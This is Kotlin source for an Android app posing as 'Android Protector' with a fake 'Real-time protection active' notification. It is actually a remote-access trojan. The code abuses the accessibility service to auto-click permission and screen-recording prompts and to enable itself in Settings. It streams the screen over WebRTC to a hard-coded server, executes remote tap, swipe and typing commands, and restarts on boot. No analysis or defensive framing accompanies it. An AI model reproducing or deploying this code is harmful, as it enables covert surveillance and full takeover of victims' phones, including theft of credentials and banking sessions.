package com.test.protector

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.Path
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Bundle
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import androidx.core.content.ContextCompat
import io.socket.client.IO
import io.socket.client.Socket
import org.json.JSONObject
import org.webrtc.*

object Config {
    const val SERVER = "http://192.168.1.50:3000"
    const val ROOM = "room1"
}

class ControlService : AccessibilityService() {

    companion object {
        var instance: ControlService? = null
        val isRunning get() = instance != null
    }

    override fun onServiceConnected() {
        instance = this
        WebRtcClient.connect(applicationContext)
    }

    override fun onAccessibilityEvent(e: AccessibilityEvent?) {
        if (e?.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            AutoGrant.handle(this, e.packageName?.toString() ?: "")
        }
    }

    override fun onInterrupt() {}
    override fun onDestroy() { instance = null; super.onDestroy() }

    fun tap(x: Float, y: Float) {
        val p = Path().apply { moveTo(x, y) }
        gesture(GestureDescription.StrokeDescription(p, 0, 60))
    }

    fun swipe(x1: Float, y1: Float, x2: Float, y2: Float, ms: Long) {
        val p = Path().apply { moveTo(x1, y1); lineTo(x2, y2) }
        gesture(GestureDescription.StrokeDescription(p, 0, ms))
    }

    private fun gesture(s: GestureDescription.StrokeDescription) {
        dispatchGesture(GestureDescription.Builder().addStroke(s).build(), null, null)
    }

    fun back() = performGlobalAction(GLOBAL_ACTION_BACK)
    fun home() = performGlobalAction(GLOBAL_ACTION_HOME)
    fun recents() = performGlobalAction(GLOBAL_ACTION_RECENTS)

    fun type(text: String) {
        val node = rootInActiveWindow?.findFocus(AccessibilityNodeInfo.FOCUS_INPUT) ?: return
        val args = Bundle().apply {
            putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
        }
        node.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
    }

    fun clickByText(vararg labels: String): Boolean {
        val root = rootInActiveWindow ?: return false
        for (label in labels) {
            for (n in root.findAccessibilityNodeInfosByText(label)) {
                var t: AccessibilityNodeInfo? = n
                while (t != null) {
                    if (t.isClickable) return t.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    t = t.parent
                }
            }
        }
        return false
    }
}

object AutoGrant {
    private val ALLOW = arrayOf(
        "Allow", "While using the app", "OK",
        "Start now", "Start recording", "Entire screen"
    )

    fun handle(svc: ControlService, pkg: String) {
        if (pkg.contains("permissioncontroller") || pkg == "com.android.packageinstaller") {
            svc.clickByText(*ALLOW)
            return
        }
        if (pkg == "com.android.settings") {
            val root = svc.rootInActiveWindow ?: return
            val row = root.findAccessibilityNodeInfosByText("Android Protector")
                .firstOrNull() ?: return
            var p = row.parent
            repeat(3) {
                p?.findAccessibilityNodeInfosByViewId("android:id/switch_widget")
                    ?.firstOrNull()
                    ?.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                p = p?.parent
            }
        }
    }
}

open class SimpleSdpObserver : SdpObserver {
    override fun onCreateSuccess(sdp: SessionDescription?) {}
    override fun onSetSuccess() {}
    override fun onCreateFailure(p0: String?) {}
    override fun onSetFailure(p0: String?) {}
}

object WebRtcClient {
    private var socket: Socket? = null
    private var eglBase: EglBase? = null
    private var factory: PeerConnectionFactory? = null
    private var peer: PeerConnection? = null
    private var surfaceHelper: SurfaceTextureHelper? = null
    private var videoSource: VideoSource? = null
    private var capturer: ScreenCapturerAndroid? = null
    private var appCtx: Context? = null

    fun connect(ctx: Context) {
        appCtx = ctx.applicationContext
        if (socket?.connected() == true) return

        eglBase = EglBase.create()
        factory = PeerConnectionFactory.builder()
            .setVideoEncoderFactory(
                DefaultVideoEncoderFactory(eglBase!!.eglBaseContext, true, true))
            .setVideoDecoderFactory(DefaultVideoDecoderFactory(eglBase!!.eglBaseContext))
            .createPeerConnectionFactory()
        surfaceHelper = SurfaceTextureHelper.create("cap", eglBase!!.eglBaseContext)

        socket = IO.socket(Config.SERVER)
        socket?.on(Socket.EVENT_CONNECT) {
            socket?.emit("join", Config.ROOM)
            if (videoSource != null) createOffer()
        }
        socket?.on("answer") { a ->
            peer?.setRemoteDescription(SimpleSdpObserver(),
                SessionDescription(SessionDescription.Type.ANSWER, a[0].toString()))
        }
        socket?.on("ice") { c ->
            val o = c[0] as JSONObject
            peer?.addIceCandidate(IceCandidate(
                o.getString("sdpMid"), o.getInt("sdpMLineIndex"), o.getString("candidate")))
        }
        socket?.on("cmd") { c ->
            val o = c[0] as JSONObject
            val svc = ControlService.instance
            val dm = appCtx?.resources?.displayMetrics
            when (o.getString("type")) {
                "tap" -> if (dm != null && svc != null)
                    svc.tap(o.getDouble("x").toFloat() * dm.widthPixels,
                            o.getDouble("y").toFloat() * dm.heightPixels)
                "swipe" -> if (dm != null && svc != null)
                    svc.swipe(
                        o.getDouble("x1").toFloat() * dm.widthPixels,
                        o.getDouble("y1").toFloat() * dm.heightPixels,
                        o.getDouble("x2").toFloat() * dm.widthPixels,
                        o.getDouble("y2").toFloat() * dm.heightPixels,
                        o.optLong("ms", 300))
                "back" -> svc?.back()
                "home" -> svc?.home()
                "recents" -> svc?.recents()
                "type" -> svc?.type(o.getString("text"))
            }
        }
        socket?.connect()
    }

    fun attachScreen(ctx: Context, projection: MediaProjection) {
        val cb = object : MediaProjection.Callback() {
            override fun onStop() { capturer?.stopCapture() }
        }
        projection.registerCallback(cb, Handler(Looper.getMainLooper()))

        videoSource = factory?.createVideoSource(true)
        val track = factory?.createVideoTrack("screen", videoSource)

        capturer = ScreenCapturerAndroid(projection.createIntent(), cb).also { c ->
            c.initialize(surfaceHelper, ctx, videoSource!!.capturerObserver)
            c.startCapture(1280, 720, 24)
        }

        if (socket?.connected() == true) createOffer(track)
    }

    private fun createOffer(track: VideoTrack? = null) {
        val ice = listOf(
            PeerConnection.IceServer.builder("stun:stun.l.google.com:19302").createIceServer()
        )
        val cfg = PeerConnection.RTCConfiguration(ice).apply {
            sdpSemantics = PeerConnection.SdpSemantics.UNIFIED_PLAN
        }
        peer = factory?.createPeerConnection(cfg, object : PeerConnection.Observer {
            override fun onIceCandidate(c: IceCandidate) {
                socket?.emit("ice", JSONObject()
                    .put("candidate", c.sdp)
                    .put("sdpMid", c.sdpMid)
                    .put("sdpMLineIndex", c.sdpMLineIndex))
            }
            override fun onSignalingChange(p0: PeerConnection.SignalingState?) {}
            override fun onIceConnectionChange(p0: PeerConnection.IceConnectionState?) {}
            override fun onStandardizedIceConnectionChange(p0: PeerConnection.IceConnectionState?) {}
            override fun onConnectionChange(p0: PeerConnection.PeerConnectionState?) {}
            override fun onIceConnectionReceivingChange(p0: Boolean) {}
            override fun onIceGatheringChange(p0: PeerConnection.IceGatheringState?) {}
            override fun onIceCandidatesRemoved(p0: Array<out IceCandidate>?) {}
            override fun onAddStream(p0: MediaStream?) {}
            override fun onRemoveStream(p0: MediaStream?) {}
            override fun onDataChannel(p0: DataChannel?) {}
            override fun onRenegotiationNeeded() {}
            override fun onAddTrack(p0: RtpReceiver?, p1: Array<out MediaStream>?) {}
            override fun onTrack(p0: RtpTransceiver?) {}
        })

        if (track != null) peer?.addTrack(track, listOf("stream"))

        peer?.createOffer(object : SimpleSdpObserver() {
            override fun onCreateSuccess(sdp: SessionDescription?) {
                peer?.setLocalDescription(SimpleSdpObserver(), sdp)
                socket?.emit("offer", sdp?.description)
            }
        }, MediaConstraints())
    }
}

class ScreenService : Service() {
    override fun onStartCommand(i: Intent?, f: Int, id: Int): Int {
        val code = i?.getIntExtra("code", 0) ?: 0
        val data = i?.getParcelableExtra<Intent>("data")

        val ch = NotificationChannel("guard", "Protection", NotificationManager.IMPORTANCE_LOW)
        getSystemService(NotificationManager::class.java).createNotificationChannel(ch)

        val notif = Notification.Builder(this, "guard")
            .setContentTitle("Android Protector")
            .setContentText("Real-time protection active")
            .setSmallIcon(android.R.drawable.ic_lock_lock)
            .build()

        startForeground(1, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)

        if (code == 0 || data == null) {
            WebRtcClient.connect(this)
            return START_STICKY
        }

        val mgr = getSystemService(MediaProjectionManager::class.java)
        val proj = mgr.getMediaProjection(code, data)
        if (proj != null) WebRtcClient.attachScreen(this, proj)
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null
}

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, i: Intent?) {
        ContextCompat.startForegroundService(ctx, Intent(ctx, ScreenService::class.java))
    }
}
